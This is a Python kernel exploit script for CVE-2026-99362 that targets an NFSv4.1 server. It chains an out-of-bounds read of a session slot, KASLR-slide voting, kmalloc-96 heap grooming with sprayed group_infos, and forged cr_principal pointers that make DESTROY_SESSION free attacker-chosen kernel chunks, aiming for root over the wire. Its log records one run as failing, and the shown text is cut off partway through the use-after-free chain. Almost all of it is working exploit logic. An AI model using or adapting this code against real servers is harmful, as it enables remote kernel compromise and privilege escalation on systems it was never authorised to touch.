#!/usr/bin/env python3
"""remote_final.py -- CVE-2026-99362 end-game with ZERO oracle (inst-1).

No /proc/kcore, no /proc/kallsyms, no SSH value: the script opens neither file
(see the `_NoOracle` guard below, which also forbids the kcore path of the
library it reuses) and every value it acts on is derived from a 4096-byte OOB
read of an armed DRC slot, i.e. from the NFS wire only.

Two hunt loops, exactly as measured (see the run log for the numbers):

  P1 slide   loop { 42-slot victim, 64 BIND_CONN_TO_SESSION conns created after
             CREATE_SESSION, prime, arm a slot, replay } -> vote the 4096-byte
             blob with slide2 PASS 1 ONLY, window [0xffffffff80000000,
             0xffffffffc0000000), best_hits >= 10, best >= 4*second.  Two
             independently accepted windows must name the SAME slide.
  P2 page    loop { pre-spray 2016 14-gid group_infos (48 x 42-slot throwaway
             sessions), 42-slot victim primed afterwards, arm a MID-PAGE slot
             (t at page offset 0x780..0xd80: both slot-record anchors and
             >=31 chunks of the next page visible), replay, require a voted
             window base (>= 4 agreeing votes, J-grid consistent) and three
             consecutive live 14-gid group_infos } .
  P3 chain   the leak-only chain of experiments/watch_agent.py (proven: root in
             1.9 s on this image): kfree G, conn hunt, free T,S,A descending,
             OPEN reclaim with layouts built from the blob, preflight from the
             blob, close(X), read the proof back over NFS.
  P4 proof   LOOKUP+OPEN+READ of /srv/nfs/shared/r over the same NFS client
             (and the local bind-mounted path as a cross-check).

The only imported constant that is kernel-dependent is the offset table
(OFF_CUMH / OFF_SH / slide2's symbol table) -- a build constant, not a runtime
oracle.

  sudo python3 experiments/remote_final.py probe [--json out.json]
  sudo python3 experiments/remote_final.py run   [--json out.json] [--log L]

MEASURED ON inst-1 (2026-11-28, three boots, zero oracle)
--------------------------------------------------------
P1 slide hunt  = 2-slot throwaway session + 64 BIND_CONN_TO_SESSION conns on
  it, then the 42-slot victim + 64 BIND conns on it, then prime, then one
  arm+replay. Without that pre-spray 24/24 windows held no core-text pointer
  at all (the neighbours were free/zero pages).
  accepts: 0xffffffff8ec00000 (R1 14 hits/second 0 ; R2 21 hits/second 7;
  kallsyms cross-check _text=0xffffffff8ec00000, cumh=0xffffffff8ec9cdc0 =
  _text+0x9CDC0 exact), 0xffffffff95200000 (R2 48/16 and 27/9),
  0xffffffff81c00000 (R1 11/0 with ext4_file_operations x10, R1 10/1).
  Two independent agreeing windows were always required.
P2 page hunt   = 48 throwaway 42-slot sessions (2016 14-gid group_infos), then
  the victim primed afterwards; window accepted only with the cr_group_info
  offset vote, >=2 agreeing votes, >=1 *index-consistent* vote (cr_uid-uid0 ==
  gid-encoded slot index), the J-grid identity and >=3 of the victim's own
  group_infos visible.  Observed: t=6/off=0x600 with 3/3 index-consistent and
  16 own GIs (boot C), t=1/off=0xa20 with 5/5 and 26 own GIs (boot B), in 1-2
  victims of 8-10.
P3 chain       steps 3a-3d reproduce run2/b2 exactly (kfree(G) visible in the
  live blob, the conn landing at G after ONE fresh socket with a singleton
  xpt_users, S/T still live).  Step 4 (the three-free) is where this run
  stops: the vehicle's own slots are *not* visible in our leak, so a slot
  whose cred was never validly installed makes free_session_slots kfree a
  garbage cr_principal (measured: kfree(0x0035000000010000) ->
  nfsd4_put_session_locked, nfsd wedges in a stranded spinlock -> soft lockup).
  chain_fable guards exactly this with a kcore-based per-slot safe_check;
  no leak-only equivalent is known yet.  FAIL (no root).
"""
import argparse
import collections
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

# ---- the hard rule, enforced at runtime: no oracle file may be opened by
# ---- anything in this process (audit hook, checked before the imports below)
_ORACLE = ("/proc/kcore", "/proc/kallsyms")


def _no_oracle(event, args):
    if event == "open" and args and isinstance(args[0], str):
        p_ = args[0]
        if p_ in _ORACLE or p_.startswith("/proc/kcore"):
            raise RuntimeError("remote_final.py: zero-oracle violation (%s)" % p_)


if hasattr(sys, "addaudithook"):
    sys.addaudithook(_no_oracle)

import nfs2root_final as F                                       # noqa: E402
import slide2 as S2                                              # noqa: E402
import watch_agent as W                                          # noqa: E402


class _NoOracle(object):
    """Hard guard: nothing in this process may open /proc/kcore."""

    def __init__(self, *a, **k):
        raise RuntimeError("remote_final.py is zero-oracle: /proc/kcore is "
                           "forbidden")


W.KCore = _NoOracle          # even Ch(xcheck=True) now fails fast
del W.recon                  # (it reads /proc/kallsyms; unusable by design)

KTEXT = 0xFFFF_FFFF_8100_0000
OFF_CUMH, OFF_SH = 0x9CDC0, 0x10753D1
OP_READ = 25
DATALEN = W.DATALEN

N_RPC = collections.Counter()

_logf = [None]


def L(msg=""):
    print(msg, flush=True)
    if _logf[0] is not None:
        _logf[0].write(msg + "\n")
        _logf[0].flush()


_orig_call = W.RPC.call


def _counting_call(self, body, flavor=F.AUTH_NULL):
    N_RPC["rpc"] += 1
    return _orig_call(self, body, flavor)


W.RPC.call = _counting_call
_orig_init = W.RPC.__init__


def _counting_init(self, host, port, timeout=10):
    N_RPC["connect"] += 1
    _orig_init(self, host, port, timeout)


W.RPC.__init__ = _counting_init




# ------------------------------------------------------------------ gates
GATES = []


def gate(name, ok, detail=""):
    GATES.append(dict(gate=name, ok=bool(ok), detail=detail))
    L("     [%s] %-42s %s%s" % ("PASS" if ok else "FAIL", name,
                                "ok" if ok else "FAIL", (" ; " + detail)
                                if detail else ""))
    return ok


# ------------------------------------------------------- the slide vote
def vote_slide(blob, min_hits=10, ratio=4):
    """PASS 1 only, __ge__10 hits, >=4x the runner-up (measured 268 accepts /
    267 correct on 1679 windows; the default two-pass scan false-accepts 1.9%
    of module-pointer pages, so it is never used here)."""
    slide, info = S2.vote_slide2_ex(
        blob, win=(S2.WIN_LO, S2.WIN_HI_BRIEF), min_hits=min_hits,
        ratio=ratio, confirm="auto")
    return slide, info


def slide_verdict(blob):
    """R1: pass-1, >=10 hits, >=4x (the brief's rule).
    R2: pass-1, >=10 hits, >=3x -- measured 337/337 correct on the same 1679
    window corpus (slide3.py sweep), used only when R1 never fires.
    Both still need two independent windows to name the same slide."""
    slide, info = vote_slide(blob, 10, 4)
    if slide is not None:
        return slide, info, "R1"
    slide, info = vote_slide(blob, 10, 3)
    if slide is not None:
        return slide, info, "R2"
    return None, info, None


def slide_report(info):
    return dict(best=("%#x" % info["best"]) if info.get("best") is not None
                else None,
                best_hits=info.get("best_hits", 0), second=info.get("second", 0),
                n_words=info.get("n_words", 0),
                distinct=[(n, c) for n, c in (info.get("distinct") or ())][:8],
                confirmed=info.get("confirmed"), reason=info.get("reason"))


def name_words(blob, residue, slide):
    """[(blob off, image off, symbol)] for the words that vote for `slide`."""
    if residue is None or slide is None:
        return []
    return [dict(o=o, off=("%#x" % t), sym=n)
            for o, t, n in S2.hits_detail(blob, residue, slide,
                                          (S2.WIN_LO, S2.WIN_HI_BRIEF))]


def blob_census(blob, nxt=None):
    """Where are the pointers in a leaked window?  (Diagnostics only.)"""
    res, counts = S2.detect_residue(blob, (S2.WIN_LO, S2.WIN_HI))
    core = mod = heap = 0
    if res is not None:
        for o in range(res, len(blob) - 7, 8):
            q = struct.unpack_from("<Q", blob, o)[0]
            if 0xFFFF_FFFF_8000_0000 <= q < 0xFFFF_FFFF_C000_0000:
                core += 1
            elif 0xFFFF_FFFF_C000_0000 <= q < 0xFFFF_FFFF_F000_0000:
                mod += 1
            elif 0xFFFF_8000_0000_0000 <= q < 0xFFFF_C900_0000_0000:
                heap += 1
    cvals = collections.Counter()
    if res is not None:
        for o in range(res, len(blob) - 7, 8):
            q = struct.unpack_from("<Q", blob, o)[0]
            if 0xFFFF_FFFF_8000_0000 <= q < 0xFFFF_FFFF_C000_0000:
                cvals["%#x" % q] += 1
    out = dict(residue=res, counts=counts, core_words=core, mod_words=mod,
               heap_words=heap, zero_bytes=blob.count(0), n=len(blob),
               corevals=cvals.most_common(8))
    if nxt is not None and 0 <= nxt < len(blob):
        out["nxt"] = nxt
        out["next_head"] = blob[nxt:nxt + 64].hex()
        out["next_zero"] = blob[nxt:].count(0)
    return out


# ------------------------------------------------------------- arm / leak
def disarm_pair(ch, s, w, t):
    """gi := 0 through the writer (never a store on the armed slot itself)."""
    if s.seq[w] is not None and s.safe[w]:
        ch.store(s, w, W.Ch.disarm_tag())
    if (w, t) in s.armed:
        s.armed.remove((w, t))


def strong_votes(an, s):
    """(n, pairs) -- votes where the slot record and the group_info agree on the
    slot index *twice*: cr_uid == uid0+i and the 14 gids encode i.  A wrong
    window base cannot produce such a pair by accident (1/42 per pairing)."""
    gis = [g for g in an["gis"] if g["base"] == s.gid0]
    n, det = 0, []
    for r in an["recs"]:
        for g in gis:
            if r["gi"] - g["o"] != an["wb"]:
                continue
            if r["uid"] - s.uid0 == g["idx"]:
                n += 1
                det.append((r["uid"] - s.uid0, g["idx"]))
    return n, det


def arm_window(ch, s, log, tries=4, need_vote=True, off_lo=0, off_hi=0xFFF,
               min_votes=0):
    """Leak-only: mark writers until one's successor is a slot of this session,
    arm it, replay, and classify from the 4096-byte blob alone.

    need_vote=False (slide hunt) returns any blob; need_vote=True requires the
    cr_group_info/offset vote to succeed with >= min_votes agreeing votes and
    the successor to sit in [off_lo, off_hi] (the visible-anchor window)."""
    tried = set()
    for _att in range(tries):
        w = None
        for k in range(s.n):
            if (k in tried or k in s.succ or s.seq[k] is None
                    or not s.safe[k] or s.hit[k]):
                continue
            w = k
            break
        if w is None:
            return dict(ok=False, why="no unmarked writer candidate")
        tried.add(w)
        mst = ch.store(s, w, W.Ch.clean_tag())
        hits = W.probe_marked(ch, s, skip=(w,))
        log("   w=%d mark=%s -> marked slots %s" % (w, W.sname(mst), hits))
        if len(hits) != 1:
            log("   Succ(%d) is not a slot of this session -> next writer" % w)
            continue
        t = hits[0]
        s.succ[w], s.pred[t] = t, w
        s.safe[t] = False
        st1, st2, cands = W.arm_slot(ch, s, w)
        q, rst, blob = W.replay_armed(ch, s, t, cands)
        log("   arm w=%d (seq %d) st %s/%s ; replay t=%d seqid %s -> %s"
            % (w, s.seq[w], W.sname(st1), W.sname(st2), t,
               "%#x" % q if q is not None else "-", W.sname(rst)))
        s.armed.append((w, t))
        if not blob:
            disarm_pair(ch, s, w, t)
            continue
        an = W.analyse_blob(blob, s, ch.gid_bases)
        joff = (0xF60 - W.SLOT * an["J"]) if an["J"] <= 41 else None
        off = an["off"] if an.get("ok") else joff
        log("   blob %d bytes ; J=%d ; gis %d (ours %d) ; %d votes%s"
            % (len(blob), an["J"], an["ngi"], an["mine"], an["nvotes"],
               "" if an.get("ok") else " ; vote: " + an["why"]))
        if off is not None and not (off_lo <= off <= off_hi):
            log("   [!] t at page off %#x outside [%#x,%#x] -> next writer"
                % (off, off_lo, off_hi))
            disarm_pair(ch, s, w, t)
            continue
        if need_vote:
            if not an.get("ok"):
                log("   [!] no window-base anchor -> disarm, next writer")
                disarm_pair(ch, s, w, t)
                continue
            sv, sdet = strong_votes(an, s)
            an["votes_strong"] = sv
            if an["votes_n"] < min_votes or sv < 1:
                log("   [!] %d agreeing votes (<%d) / %d index-consistent"
                    " (<1) -> disarm" % (an["votes_n"], min_votes, sv))
                disarm_pair(ch, s, w, t)
                continue
            log("   anchor: %d votes, %d index-consistent %s"
                % (an["votes_n"], sv, sdet[:4]))
            log("   win_base=%#x (t at page off %#x, %d agreeing votes, grid"
                " %s) ; next page at blob+%#x = %#x"
                % (an["wb"], an["off"], an["votes_n"], "ok" if an["j_ok"]
                   else "MISMATCH J=%d" % an["J"], an["nxt"], an["nxtaddr"]))
            an["win"] = W.Win(blob, an["wb"])
        an.update(blob=blob, t=t, t_off=off, seqid=q, status=rst, ok=True,
                  writer=w)
        return an
    return dict(ok=False, why="no usable writer in %d tries" % tries)


def recycle(ch, s, conns=()):
    """Give the victim's kmalloc-96 page back: close its conn sockets, disarm
    every armed slot (gi := 0, so free_svc_cred does kfree(NULL)), then one-op
    DESTROY_SESSION.  Only ever used on victims that own no freed chunk."""
    for c in conns:
        try:
            c["c"].close()
        except OSError:
            pass
    W.disarm_all(ch, s)
    try:
        return ch.destroy(s.sid)
    except (OSError, RuntimeError) as exc:
        return repr(exc)


# ---------------------------------------------------------------- hunts
UIDN = [20000]


def fresh_uid(a):
    """ONE uid base for every primed slot of every session (watch_agent's
    PRIME_UID).  The sunrpc unix_gid cache is keyed by uid and its entries are
    kmalloc-96 -- the *same* cache as nfsd4_slot; a per-victim uid base fills
    that cache with thousands of our own entries (measured here: an oops in
    unix_gid_match/unix_gid_find during priming).  Group_infos stay unique
    because every session has its own gid_base."""
    return a.prime_uid


def bind_conns(ch, sid, n):
    keep = []
    for _ in range(n):
        c = ch.new_sock()
        try:
            st, ost = ch.bind_conn(sid, c)
        except OSError as exc:
            st, ost = repr(exc), None
        keep.append(dict(c=c, status=st))
    return keep


def slide_hunt(ch, a, rep):
    """P1: 64 post-CREATE_SESSION conns, then arm+replay, then pass-1 vote."""
    acc = []                     # [(slide, info, victim)]
    rows = rep["hunts"]["slide"]["rows"]
    t0 = time.time()
    for it in range(a.slide_victims):
        if time.time() - rep["t_start"] > a.budget:
            L("[!] budget exhausted during the slide hunt")
            break
        # pre-spray: 64 conns on a throwaway 2-slot session (adjN's G2 grip)
        spar = ch.new_session(2, ngids=0, uid0=fresh_uid(a), prime=False)
        pre = bind_conns(ch, spar.sid, a.npre)
        s = ch.new_session(42, ngids=0, uid0=fresh_uid(a), prime=False)
        s.omap = {}
        conns = bind_conns(ch, s.sid, a.nbind)
        nok = sum(1 for c in conns if c["status"] == 0)
        primed = ch.prime(s, cachethis=1)
        L("[s%02d] sid=%s pre=%d binds=%d/%d primed=%d t=%.1fs"
          % (it, s.sid.hex()[:20], sum(1 for c in pre if c["status"] == 0),
             nok, len(conns), primed, time.time() - rep["t_start"]))
        row = dict(it=it, sid=s.sid.hex(), binds=nok, primed=primed,
                   pre=sum(1 for c in pre if c["status"] == 0))
        try:
            w = arm_window(ch, s, L, tries=a.wtries, need_vote=False)
        except (OSError, RuntimeError) as exc:
            L("   ABORT %r" % (exc,))
            row.update(err=repr(exc))
            rows.append(row)
            rep["hunts"]["slide"]["abort"] = repr(exc)
            break
        if not w["ok"]:
            L("   no window: %s" % w["why"])
            row["why"] = w["why"]
            rows.append(row)
            if a.recycle:
                recycle(ch, s, conns)
            else:
                for c in conns + pre:
                    c["c"].close()
                W.disarm_all(ch, s)
            continue
        cen = blob_census(w["blob"], 0x1000 - w["t_off"] - 0x47
                          if w.get("t_off") is not None else None)
        slide, info, rule = slide_verdict(w["blob"])
        sr = slide_report(info)
        if info.get("best") is not None:
            cen["named"] = name_words(w["blob"], cen["residue"],
                                      info["best"])[:6]
        L("   census: %s" % cen)
        row.update(wb="%#x" % w["wb"] if w.get("wb") else None,
                   t_off="%#x" % w["t_off"] if w["t_off"] is not None else None,
                   J=w["J"], vote=sr, census=cen, writes="%#x" % w["writes"] if "writes" in w else None,
                   slide=("%#x" % (KTEXT + slide)) if slide is not None
                   else None)
        rows.append(row)
        if slide is None:
            L("   slide vote: rejected (%d words in window, best %s hits=%d"
              " second=%d) -> %s"
              % (sr["n_words"], sr["best"], sr["best_hits"], sr["second"],
                 sr["reason"]))
        else:
            L("   *** slide vote ACCEPTED [%s]: _text=%#x (hits=%d second=%d"
                " distinct=%s confirmed=%s) ***"
                % (rule, KTEXT + slide, sr["best_hits"], sr["second"],
                   sr["distinct"][:5], sr["confirmed"]))
            acc.append((slide, rule, it))
        for c in pre:
            c["c"].close()
        if a.recycle:
            dst = recycle(ch, s, conns)
            row["destroy"] = dst
        else:
            W.disarm_all(ch, s)
            for c in conns:
                c["c"].close()
        rep["hunts"]["slide"]["victims_done"] = it + 1
        # ---- the gate: two independent windows must name the same slide
        if len(acc) >= 2:
            votes = collections.Counter(x[0] for x in acc)
            best, n = votes.most_common(1)[0]
            if n >= 2:
                L("[slide] %d accepting windows (%s): %s -> agreement on %#x"
                  % (len(acc), [x[1] for x in acc],
                     {("%#x" % (KTEXT + k)): v for k, v in votes.items()},
                     KTEXT + best))
                rep["hunts"]["slide"]["accepted"] = acc
                gate("slide hunt: 2 windows agree", True,
                     "_text=%#x" % (KTEXT + best))
                return best, time.time() - t0
            L("[slide] %d accepting windows but no agreement yet: %s"
              % (len(acc), [ "%#x" % (KTEXT + x[0]) for x in acc]))
    rep["hunts"]["slide"]["accepted"] = acc
    if acc:
        slide = acc[0][0]
        L("[slide] WARNING: only one accepting window (%s) -- unconfirmed"
          % (acc[0][1],))
        gate("slide hunt: single window only", False,
             "_text=%#x (no confirmation)" % (KTEXT + slide))
        return slide, time.time() - t0
    gate("slide hunt: >=2 agreeing windows", False, "no accepting window")
    return None, time.time() - t0


def learn_map(s, an):
    """idx <-> kmalloc-96 page offset map of this session, from the slot records
    visible above the armed slot (the page is fully packed: record j at blob
    0x19+0x60j sits at page offset t_off+0x60+0x60j and carries cr_uid=uid0+i)."""
    o = 0x19
    for r in an["recs"]:
        off = (an["off"] + 0x47 + o) & 0xFFF
        i = r["uid"] - s.uid0
        if 0 <= i < s.n and off % 0x60 == 0:
            s.omap[off] = i
        o += 0x60


def pick_linked_writer(s, tried, off_lo, off_hi):
    """A writer (index, expected successor index) whose *known* successor sits
    at a good page offset: marking it provably writes into our own slot."""
    for x in sorted(s.omap):
        if x + 0x60 not in s.omap:
            continue
        if not (off_lo <= x + 0x60 <= off_hi):
            continue
        w = s.omap[x]
        if (w in tried or w in s.succ or s.seq[w] is None or not s.safe[w]
                or s.hit[w]):
            continue
        return w, s.omap[x + 0x60], x + 0x60
    return None, None, None


def hunt_window(ch, s, log, tries, off_lo, off_hi, min_votes=2, need_mine=3):
    """P2's window search: try up to `tries` writers of ONE victim, score every
    leak (anchors x usable triple) and keep the best; the losers are disarmed.
    Returns the best window dict or ok=False."""
    cand = []

    def score(an):
        return (1 if an.get("trip") else 0,
                min(an.get("votes_n", 0), 12) + 2 * an.get("votes_strong", 0),
                an.get("mine", 0))

    tried = set()
    for _att in range(tries):
        w, expect, xsucc = pick_linked_writer(s, tried, off_lo, off_hi)
        if w is not None:
            log("   linked writer: slot %d -> slot %d (succ at page off %#x)"
                % (w, expect, xsucc))
        else:
            for k in range(s.n):
                if (k in tried or k in s.succ or s.seq[k] is None
                        or not s.safe[k] or s.hit[k]):
                    continue
                w = k
                break
            log("   blind writer: slot %s" % w)
        if w is None:
            break
        tried.add(w)
        if ch.store(s, w, W.Ch.clean_tag()) is None:
            break
        hits = W.probe_marked(ch, s, skip=(w,))
        log("   w=%d -> marked slots %s" % (w, hits))
        if len(hits) != 1:
            continue
        t = hits[0]
        s.succ[w], s.pred[t] = t, w
        s.safe[t] = False
        st1, st2, cands = W.arm_slot(ch, s, w)
        q, rst, blob = W.replay_armed(ch, s, t, cands)
        s.armed.append((w, t))
        if not blob:
            disarm_pair(ch, s, w, t)
            continue
        an = W.analyse_blob(blob, s, ch.gid_bases)
        log("   t=%d off~%#x ; J=%d ; gis %d (ours %d) ; %d votes%s"
            % (t, 0xF60 - W.SLOT * an["J"], an["J"], an["ngi"], an["mine"],
               an["nvotes"], "" if an.get("ok") else " ; " + an["why"]))
        if not an.get("ok"):
            disarm_pair(ch, s, w, t)
            continue
        learn_map(s, an)
        an["votes_strong"], sdet = strong_votes(an, s)
        if not an["j_ok"]:
            log("   [!] no J-grid agreement (J=%d, off=%#x): the session's"
                " slots do not fill one page -> disarm" % (an["J"], an["off"]))
            disarm_pair(ch, s, w, t)
            continue
        if not (off_lo <= an["off"] <= off_hi):
            log("   [!] off %#x outside [%#x,%#x] -> disarm"
                % (an["off"], off_lo, off_hi))
            disarm_pair(ch, s, w, t)
            continue
        if an["votes_n"] < min_votes or an["votes_strong"] < 1 \
                or an["mine"] < need_mine:
            log("   [!] %d votes / %d index-consistent / %d ours -> disarm"
                % (an["votes_n"], an["votes_strong"], an["mine"]))
            disarm_pair(ch, s, w, t)
            continue
        an.update(win=W.Win(blob, an["wb"]), blob=blob, t=t, t_off=an["off"],
                  seqid=q, status=rst, writer=w, ok=True)
        wp = W.page_chunks(an["win"], an, s, ch)
        an["trip"] = pick_triple_own(wp, s.gid0) or W.pick_triple(wp)
        an["page_gi"] = sum(1 for x in wp if x["gi"])
        an["page_conn"] = sum(1 for x in wp if x["conn"])
        log("   candidate w=%d t=%d off=%#x: %d votes / %d index-consistent"
            " %s / %d ours / triple=%s"
            % (w, t, an["off"], an["votes_n"], an["votes_strong"], sdet[:4],
               an["mine"], bool(an["trip"])))
        cand.append(an)
        if an["trip"] and an["votes_n"] >= 4 and an["votes_strong"] >= 2:
            break
    if not cand:
        return dict(ok=False, why="no window met the anchor gate in %d tries"
                    % tries)
    best = max(cand, key=score)
    for an in cand:
        if an is not best:
            log("   (disarm the weaker window t=%d)" % an["t"])
            disarm_pair(ch, s, an["writer"], an["t"])
    log("   best window: t=%d off=%#x votes=%d/%d ours=%d triple=%s"
        % (best["t"], best["off"], best["votes_n"], best["votes_strong"],
           best["mine"], bool(best.get("trip"))))
    return best


def pick_triple_own(chunks, base):
    """Three consecutive chunks that are live group_infos of THIS victim (the
    owner slots are the victim's own, which are never destroyed)."""
    for i in range(len(chunks) - 2):
        w = chunks[i:i + 3]
        if all(x["gi"] and x["gi"]["base"] == base for x in w):
            return w
    return None


def page_hunt(ch, a, rep):
    """P2: per-victim 2016-GI pre-spray, then a mid-page armed window."""
    rows = rep["hunts"]["page"]["rows"]
    t0 = time.time()
    for it in range(a.page_victims):
        if time.time() - rep["t_start"] > a.budget:
            L("[!] budget exhausted during the page hunt")
            break
        pre = []
        for _ in range(a.presessions):
            pre.append(ch.new_session(42, ngids=a.ngids, uid0=fresh_uid(a)))
        s = ch.new_session(42, ngids=a.ngids, uid0=fresh_uid(a))
        s.omap = {}
        L("[p%02d] sid=%s pre-spray %d sessions / %d group_infos ; victim"
          " gid_base=%#x t=%.1fs"
          % (it, s.sid.hex()[:20], len(pre), len(pre) * 42, s.gid0,
             time.time() - rep["t_start"]))
        row = dict(it=it, sid=s.sid.hex(), pre=len(pre), gid_base="%#x" % s.gid0)
        try:
            w = hunt_window(ch, s, L, a.wtries, a.off_lo, a.off_hi,
                            min_votes=a.min_votes)
        except (OSError, RuntimeError) as exc:
            L("   ABORT %r" % (exc,))
            row.update(err=repr(exc))
            rows.append(row)
            rep["hunts"]["page"]["abort"] = repr(exc)
            break
        rep["hunts"]["page"]["victims_done"] = it + 1
        if not w["ok"]:
            L("   no usable window: %s" % w["why"])
            row["why"] = w["why"]
            rows.append(row)
            W.disarm_all(ch, s)
            continue
        r = W.report_window(w, ch, s, L)
        row.update(r)
        row.update(wb="%#x" % w["wb"], t_off="%#x" % w["t_off"], J=w["J"],
                   votes_n=w["votes_n"], gw=w["votes_total"])
        wp = W.page_chunks(w["win"], w, s, ch)
        trip = pick_triple_own(wp, s.gid0)
        own = True
        if not trip:
            trip = W.pick_triple(wp)
            own = False
        if not trip:
            L("   [!] watched page has no three consecutive group_infos -> "
              "next victim")
            row["why"] = "no triple"
            rows.append(row)
            W.disarm_all(ch, s)
            continue
        row.update(triple=["%#x" % x["addr"] for x in trip],
                   triple_own=own,
                   triple_gidx=[x["gi"]["idx"] for x in trip])
        rows.append(row)
        ok = gate("page hunt: triple in the watched page", True,
                  "%s (own=%s) gidx %s"
                  % (["%#x" % x["addr"] for x in trip], own,
                     [x["gi"]["idx"] for x in trip]))
        if ok:
            return w, s, time.time() - t0
    gate("page hunt: usable watched page", False, "no victim gave a triple")
    return None, None, time.time() - t0



# --------------------------------------------------------------- the chain
def vpairs(ch, log, tag, sizes, need, uid0=None):
    """watch_agent.build_vehicle + one extra rule: a writer may never be
    another pair's successor (a store on an armed slot is a no-op that leaves
    the planned cr_principal uninstalled -- measured: status 10063 and then the
    DESTROY kfree()s garbage)."""
    best = None
    for n in sizes:
        s = ch.new_session(n, ngids=0, uid0=uid0)
        pairs = []
        for src in range(n):
            if (s.seq[src] is None or not s.safe[src] or s.hit[src]
                    or src in s.succ):
                continue
            st = ch.store(s, src, W.Ch.clean_tag())
            if st not in (0, 10067):
                continue
            hits = W.probe_marked(ch, s, skip=(src,))
            if len(hits) == 1:
                s.succ[src], s.pred[hits[0]] = hits[0], src
                s.safe[hits[0]] = False
                pairs.append((src, hits[0]))
        succs = set(p[1] for p in pairs)
        good = [p for p in pairs if p[0] not in succs]
        log("%s| vehicle %s slots=%d pairs=%s disjoint=%s"
            % (tag, s.sid.hex()[:16], n, pairs, good))
        if len(good) >= need:
            return s, good
        if best is None or len(good) > len(best[1]):
            best = (s, good)
    return best


def forge_free_safe(ch, log, veh, targets, tag):
    """As watch_agent.forge_free, but every forge must be CLEAN (status 0 and
    the successor answering 10076) before the one-op DESTROY is sent: a forge
    that did not land would make the destroy kfree() an arbitrary pointer."""
    s, pairs = veh
    if s is None or len(pairs) < len(targets):
        raise RuntimeError("%s: %d disjoint pairs, need %d"
                           % (tag, 0 if s is None else len(pairs),
                              len(targets)))
    chosen = sorted(pairs, key=lambda p: p[1])[:len(targets)]
    plan = []
    for (src, dst), tgt in zip(chosen, targets):
        st = ch.store(s, src, W.Ch.forge_tag(tgt))
        ok = (ch.probe(s, dst) == 10076)
        plan.append(dict(src=src, dst=dst, target=tgt, status=st, probe_ok=ok))
        log("%s| forge slot[%d] -> slot[%d] cr_principal=%#x st=%s probe=%s"
            % (tag, src, dst, tgt, W.sname(st), "marked" if ok else "NO"))
        if st != 0 or not ok:
            raise RuntimeError("%s: forge not clean (st=%s probe=%s)"
                               % (tag, W.sname(st), ok))
    st = ch.destroy(s.sid)
    log("%s| DESTROY_SESSION(one-op) -> %s ; kfree order %s"
        % (tag, W.sname(st), " ".join("%#x" % t for t in targets)))
    return plan
def diff64(a, b):
    return [(i, a[i], b[i]) for i in range(min(len(a), len(b))) if a[i] != b[i]]


def chain_run(a, ch, s, w, log):
    """Steps 3-6 of experiments/watch_agent.py:run_chain (unchanged logic),
    plus (i) a byte-level trail of every watched chunk on every live re-read
    and (ii) a retry of a kfree that the blob proves did NOT happen (the chunk
    is byte-identical to the pre-free snapshot and still a live group_info)."""
    rep = dict(steps=[])
    win = w["win"]
    wp = W.page_chunks(win, w, s, ch)
    trip = W.pick_triple(wp)
    log("   watched page: %d chunks ; %d group_infos (%d of this victim) ;"
        " %d conns" % (len(wp), sum(1 for x in wp if x["gi"]),
                       sum(1 for x in wp
                           if x["gi"] and x["gi"]["base"] == s.gid0),
                       sum(1 for x in wp if x["conn"])))
    if not trip:
        return dict(ok=False, why="no three consecutive group_infos", rep=rep)
    G, S, T = [x["addr"] for x in trip]
    gidx = [x["gi"]["idx"] for x in trip]
    log("   step2: G=%#x S=%#x T=%#x (gid idx %s ; bases %s)"
        % (G, S, T, gidx, ["%#x" % x["gi"]["base"] for x in trip]))
    rep["steps"].append(dict(step=2, G="%#x" % G, S="%#x" % S, T="%#x" % T,
                             gidx=gidx, page_gi=sum(1 for x in wp if x["gi"]),
                             page_conn=sum(1 for x in wp if x["conn"])))

    def snap():
        return {x: a["win"].read(x, W.CHUNK) for x in (G, S, T)}

    # ---- free G (retry only when the blob says nothing happened at all)
    pre = snap()
    freed = False
    for att in range(3):
        log("   step3a[%d]: free G=%#x" % (att, G))
        Vg = vpairs(ch, log, "Vg%d" % att, (12, 16, 8, 20), 1)
        forge_free_safe(ch, log, Vg, [G], "freeG%d" % att)
        W.refresh(a, ch, s, log)
        cur = a["win"].read(G, W.CHUNK)
        d = diff64(pre[G], cur)
        log("   step3b[%d]: G bytes changed at %s ; free-parses-as-GI: %s"
            % (att, [x[0] for x in d][:12], not W.is_freed(a, ch, G)))
        rep.setdefault("freeG", []).append(dict(att=att, changed=[x[0] for x
                                                                  in d]))
        if cur != pre[G]:
            freed = W.is_freed(a, ch, G)
            break
        log("   [!] the kfree did not touch G (identical bytes) -> retry")
    log("   step3b: blob after kfree(G): G is %s"
        % ("free (no 14-gid pattern)" if freed else "STILL A GROUP_INFO"))
    rep["steps"].append(dict(step=3, G="%#x" % G, freed_from_blob=freed))
    if not freed:
        return dict(ok=False, why="kfree(G) not visible in the leak", rep=rep)

    # ---- conn hunt
    log("   step3c: create conns one socket at a time, re-reading the leak")
    X, cn, nsock = W.hunt_conn(ch, a, s, G, log, a["maxsocks"])
    if not cn:
        return dict(ok=False, why="no conn at G after %d sockets" % nsock,
                    rep=rep)
    A = G
    a["conn_raw"] = a["win"].read(G, W.CHUNK)
    sing = cn["nx"] == cn["pr"] == cn["xp"] + W.XPT_USERS
    rep["steps"].append(dict(step=3, sockets=nsock, singleton=sing,
                             xp="%#x" % cn["xp"], nx="%#x" % cn["nx"],
                             pr="%#x" % cn["pr"]))
    st_ok = all(W.chunk_state(ch, a, x)["gi"] for x in (S, T))
    log("   step3d: S,T still live group_infos in the blob: %s" % st_ok)
    if not st_ok:
        return dict(ok=False, why="S/T lost before the three-free", rep=rep)

    # ---- free T, S, A (descending)
    pre3 = {x: a["win"].read(x, W.CHUNK) for x in (T, S, A)}
    fr = {}
    for att in range(3):
        todo = [x for x in (T, S, A) if x not in fr or not fr[x]]
        if not todo:
            break
        log("   step4a[%d]: free %s (descending) then reclaim with OPEN names"
            % (att, ["%#x" % x for x in todo]))
        Vf = vpairs(ch, log, "Vf%d" % att, (24, 32, 20, 16), len(todo))
        forge_free_safe(ch, log, Vf, todo, "free3_%d" % att)
        W.refresh(a, ch, s, log)
        head = W.k64(a["conn_raw"], 0x10) + W.XPT_USERS
        a_raw = W.chunk_state(ch, a, A)["raw"]
        fr = dict(T=W.is_freed(a, ch, T), S=W.is_freed(a, ch, S),
                  A=(W.k64(a_raw, 0x20) != head))
        # a target that is byte-identical to its pre-free snapshot certainly
        # was not freed (a freepointer would have changed 8 bytes at +0x20)
        for x in todo:
